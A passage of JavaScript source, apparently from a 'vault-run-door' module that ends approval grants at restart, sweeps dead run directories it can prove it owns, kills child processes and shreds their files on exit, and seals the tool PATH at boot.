  if (userTodos && typeof userTodos.resolvedOf === 'function' && typeof userTodos.noteFact === 'function') {
    const tBoot = now();   // the restart ended them — its time, even when they are noted at a later read
    const endGrants = () => {
      // B-a14b's remainder (r1482): a grant still live at the start ended at it — its record says so, AND the end is written for its
      // conversation × entry (the ends store): `uses` lists it, the next run is refused grant_expired saying the restart (it read
      // entry_not_runnable — «not switched on» — before). A record from before (no conversation / entry in its facts) is ended on
      // the record only
      // B-a14b's last remainder (r1823): + a PASTED grant (the owner pasted a new free entry for the request: 8 hours, no grant
      // record of its own) — its paste request's record keeps the grant's facts (src/server/vault-paste-door.js), read the same way
      // r1700 (1): an approval whose run SPENT it said «used» at the spend (the ends store, read above) — the first end stands: its
      // record ends «used» at the spend and no «restart» is written over it. r1700 (3): a record that cannot be ended is COUNTED —
      // one line for the whole sweep (a store with no whenRead, not read yet, refuses every record)
      try { const t0 = tBoot; let live = 0, failed = 0, why = ''; for (const [type, doneBy] of [[REQUEST_TYPE, 'granted'], [PASTE_TYPE, 'stored']]) for (const it of userTodos.resolvedOf(type)) { try { const f = it.resolvedFact || {}; if (it.resolvedBy === doneBy && (type === REQUEST_TYPE || f.grantedFor === '8h') && Number(f.until) > t0 && !f.endedAt) { live++; const keyed = typeof f.conv === 'string' && f.conv && f.conv.length <= 200 && typeof f.entry === 'string' && f.entry && f.entry.length <= 400; const used = keyed ? endedGrants.get(pairOf(f.conv, f.entry)) : null; if (used && used.endedBy === 'used' && used.grantAt === (Number(f.at) || 0)) { userTodos.noteFact(it.id, { endedAt: used.endedAt, endedBy: 'used' }); continue; } userTodos.noteFact(it.id, { endedAt: t0, endedBy: 'restart' }); if (keyed) noteEnded({ conv: f.conv, entries: [f.entry], once: f.grantedFor === 'once', at: Number(f.at) || 0, purpose: SS.redactSecrets(typeof f.purpose === 'string' ? f.purpose : '').text.slice(0, 400) }, 'restart', t0); } } catch (e) { if (!failed++) why = (e && e.message) || String(e); } } if (failed) log(`${failed} of ${live} live approval record(s) could not be ended at the start (the first: ${why})`); } catch { }   // one record at a time; bounded and belted as the ends file's load (the read)
      try { const t0 = tBoot, rows = new Map(); let failedA = 0, whyA = ''; for (const it of userTodos.resolvedOf(ACTION_TYPE)) { try { const f = it.resolvedFact || {}; if (it.resolvedBy === 'always' && !f.windowFor && !f.endedAt && (f.until == null || Number(f.until) > t0)) { const says = rowSays(f, rows); const end = says === 'memory' ? (f.alwaysFor === '8h' ? 'restart' : null) : says === 'replaced' ? 'replaced' : says === 'gone' ? 'revoked' : null; if (end) userTodos.noteFact(it.id, { endedAt: t0, endedBy: end }); } } catch (e) { if (!failedA++) whyA = (e && e.message) || String(e); } } if (failedA) log(`${failedA} «Always» card(s) were not judged at the start (the first: ${whyA})`); } catch { }   // an 8-hour «always» is memory too — on the road WITHOUT the use-grants store (B-a14b's last remainder, r1823/r1834): with the store «Always» is a STANDING member, the store's own row says what it is (rowSays) — a restart ends nothing; the read CATCHES UP what the row says now of every live «Always» card («replaced» / «revoked»: a change made while For you was held unread, when its road could tell no card)
    };
    if (typeof userTodos.whenRead === 'function') userTodos.whenRead(endGrants, 'a restart ends every grant'); else endGrants();
  }

  /** Boot: a run directory a previous process left (it died with its child) — shredded, once what still carries its mark is ended (row
   *  B-6bb9: ONE walk for all of them, off this loop; a machine started again since holds nothing of theirs, so none is walked for).
   *  → how many are gone; one whose leftovers could not all be looked for loses its values and keeps its mark, for the next start. */
  async function sweep() {
    let names = [];
    const dead = [], boot = PI.bootIdOf(procOpts);
    const root = runRoot();
    try { names = fs.readdirSync(root); } catch { return { n: 0, unread: '' }; }
    for (const e of names) {
      if (!e.startsWith(RUN_DIR_PREFIX)) continue;
      const p = path.join(root, e);
      let st = null; try { st = fs.lstatSync(p); } catch { continue; }
      if (!st.isDirectory() || (typeof process.getuid === 'function' && st.uid !== process.getuid())) continue;
      let owner = null; try { owner = JSON.parse(readBounded(path.join(p, OWNER_FILE), 4096).toString('utf8')); } catch { owner = null; }
      // r1152 (主开发's law — A SWEEP REMOVES ONLY WHAT IT CAN PROVE IS ITS OWN DEAD THING): a folder of this name that carries NO
      // owner mark the door could have written is not the door's to judge — it is LEFT. The door writes its mark right after it
      // makes the folder and BEFORE any value file (spawnRun: mkdtemp, then .owner, then the f<slot> files), so a folder with no
      // mark holds no value of the door's: it is another program's, a suite's scratch folder (a run root on the shared temp folder
      // shredded a running suite's copies — the red two lanes met on 2026-11-21), or a second hub's in the instant before its mark
      if (!owner || typeof owner !== 'object' || !Number.isInteger(Number(owner.pid))) continue;
      // this hub's own run is its pid AND its start: a container restarted under the same small pid is NOT this hub, so its dead
      // folder is judged, never kept forever by the pid alone — and ANOTHER hub that lives (or one that cannot be proven gone)
      // keeps its runs (the review)
      if (PI.aliveIdentity(owner) !== false) continue;
      dead.push({ e, p, since: Number(owner.starttime) || 0, here: !owner.bootId || !boot || owner.bootId === boot });
    }
    const walk = dead.filter((d) => d.here);   // the children that outlived their hub end first — then the files
    const w = await endMarked(walk.map((d) => d.e), { ...procOpts, anew: true, since: walk.length ? Math.min(...walk.map((d) => d.since)) : 0 }).catch((x) => ({ n: 0, unread: `the look for it failed (${(x && x.message) || x})` }));
    for (const d of dead) shredDir(d.p, { keepMark: d.here && !!w.unread });
    return { n: dead.length, unread: w.unread };
  }
  /** The process ends: every child, its strays and its files with it (sync — an exit handler). */
  function closeAll() { for (const rec of [...runs]) { if (rec.done) continue; killGroup(rec, 'SIGKILL'); } for (const w of [...scrubLive]) { try { w.terminate(); } catch { } } scrubLive.clear(); const left = [...runs].filter((rec) => !rec.marksDone); for (const rec of left) shredDir(rec.dir, { keepMark: true }); if (left.length) { const w = endMarkedAtExit(left.map((rec) => rec.mark), { ...procOpts, since: Math.min(...left.map((rec) => rec.since || 0)) }); for (const rec of left) shredDir(rec.dir, { keepMark: !!w.unread }); } runs.clear(); }   // every run's scrubber worker first (no worker outlives the hub's door), then the values, then the one look (row B-6bb9: it is waited for); r2161 (b): a run whose child ended (its worker answering the end) is not signalled — finish already ended its group, its marks and its files

  // round 14 (MINOR): the sealed PATH and whether `git` lives on it are computed ONCE at the door's construction (a boot step,
  // bounded — the boot law < 250 ms), never on the event loop at the first spawn (r11 fixup 1; r13's lazy memo did it at spawn #1).
  try { const t = Date.now(); const sealed = sealedPathOf(agentEnv()); sealedDirs = sealed.split(':').filter(Boolean); gitOnSeal = probeGit(sealedDirs); bootSealMs = Date.now() - t; log(`vault-run-door: sealed PATH computed at boot in ${bootSealMs} ms (git on seal: ${gitOnSeal})`); } catch (e) { log(`vault-run-door: boot seal failed (${(e && e.message) || e})`); }

  return { _storeHeld: () => (storeHeld ? { ...storeHeld } : null), scrubLive: () => scrubLive.size, scrubThreads: () => scrubMade - scrubExited, lastScrubStats: () => lastScrub, _startScrub: startScrub, run, answer, takeBack, saveRow, setRunnable, resumeGrant, forgetEntry, useRowDropped, rowFacts, runnableFor, whyNotOwn, mayUseFor, labelOf, reconcile, sweep, closeAll, onLocked, request, answerRequest, usesFor, grantPasted, useGrants, setPolicy, revokeApprovals, noteGrantStale, _bootSeal: () => ({ ms: bootSealMs, gitOnSeal }),
    listRequests: () => [...requests.values()].map((q) => ({ askId: q.askId, who: q.who, ref: q.ref, askedAt: q.askedAt })), _grants: grants, _requests: requests, _reqQuiet: reqQuiet, _ended: endedGrants, _endsHold: endsHold, _toolsHold: toolsHold, _driftNote: (toolPath, st, sha, toolName = 'gh') => driftNote(toolPath, st, sha, {}, toolName),
    listAsks: () => [...asks.values()].map((q) => ({ askId: q.askId, who: q.who, always: q.always, askedAt: q.askedAt, expiresAt: q.askedAt + VR.ASK_TTL_MS })), running: () => runs.size, ACTION_TYPE, _asks: asks, _seen: seen, _lateAsks: lateAsks, _lateOnce: lateOnce, _hostPasses: hostPasses };
}

const statusOf = (code) => STATUS[code] || 400;
module.exports = { create, classOf, statusOf, STATUS, SHRED_OVERWRITE_MAX, MORE_WORDS, ACTION_TYPE, REQUEST_TYPE, GRANT_MS, GRANT_ANSWERS, PURPOSE_MAX, REQUESTS_PER_CALLER, REQUEST_CALLERS_MAX, ASKING_LINE_OVER, ASKING_TEXT, ASKING_KEY, STORE_FILE, MARK_LABEL, RUN_DIR_PREFIX, OWNER_FILE, MARK_ENV, SEAL_NOWHERE, rootOwnedNoWrite, sha256File, sha256Fd, sealDirReal, sealedToolReal, ARGS_MAX, CWD_MAX, readBounded, endMarked, KILL_GRACE_MS, HEAD_MAX, DETAIL_MAX, LATE_TTL_MS, NO_ALWAYS, RUN_CLASS, NEVER_CLASS, redactLong };
